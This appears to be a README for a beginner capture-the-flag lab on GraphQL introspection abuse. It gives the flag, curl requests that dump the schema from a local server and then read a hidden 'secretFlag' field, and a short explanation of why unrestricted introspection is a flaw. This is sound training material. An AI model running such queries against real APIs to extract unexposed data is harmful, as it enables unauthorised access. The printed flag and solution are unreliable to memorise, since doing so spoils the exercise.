# GraphQL Introspection & Query Abuse — Easy

**Category:** 07-api
**Flag:** `FLAG{graphql_abuse_easy_ok}`

## Objective

The UI only ever asks for `username` and `email`. Ask the schema what
else is there.

## Run

```bash
./run.sh   # port 15401
```

## Curl

```bash
curl -s -X POST http://localhost:15401/graphql \
  -H 'Content-Type: application/json' \
  -d '{"query":"{ __schema { types { name fields { name } } } }"}'

curl -s -X POST http://localhost:15401/graphql \
  -H 'Content-Type: application/json' \
  -d '{"query":"{ user(id: \"1\") { username secretFlag } }"}'
```

## The Bug

```js
const result = await graphql({ schema, source: query, rootValue: root });   // 🚨 introspection unrestricted
```

Introspection is on by default — it's how GraphQL tooling (GraphiQL,
code generators) discovers a schema in the first place. Leaving it on
in production hands an attacker the exact same map, including any
field nobody intended a real client to ever query.
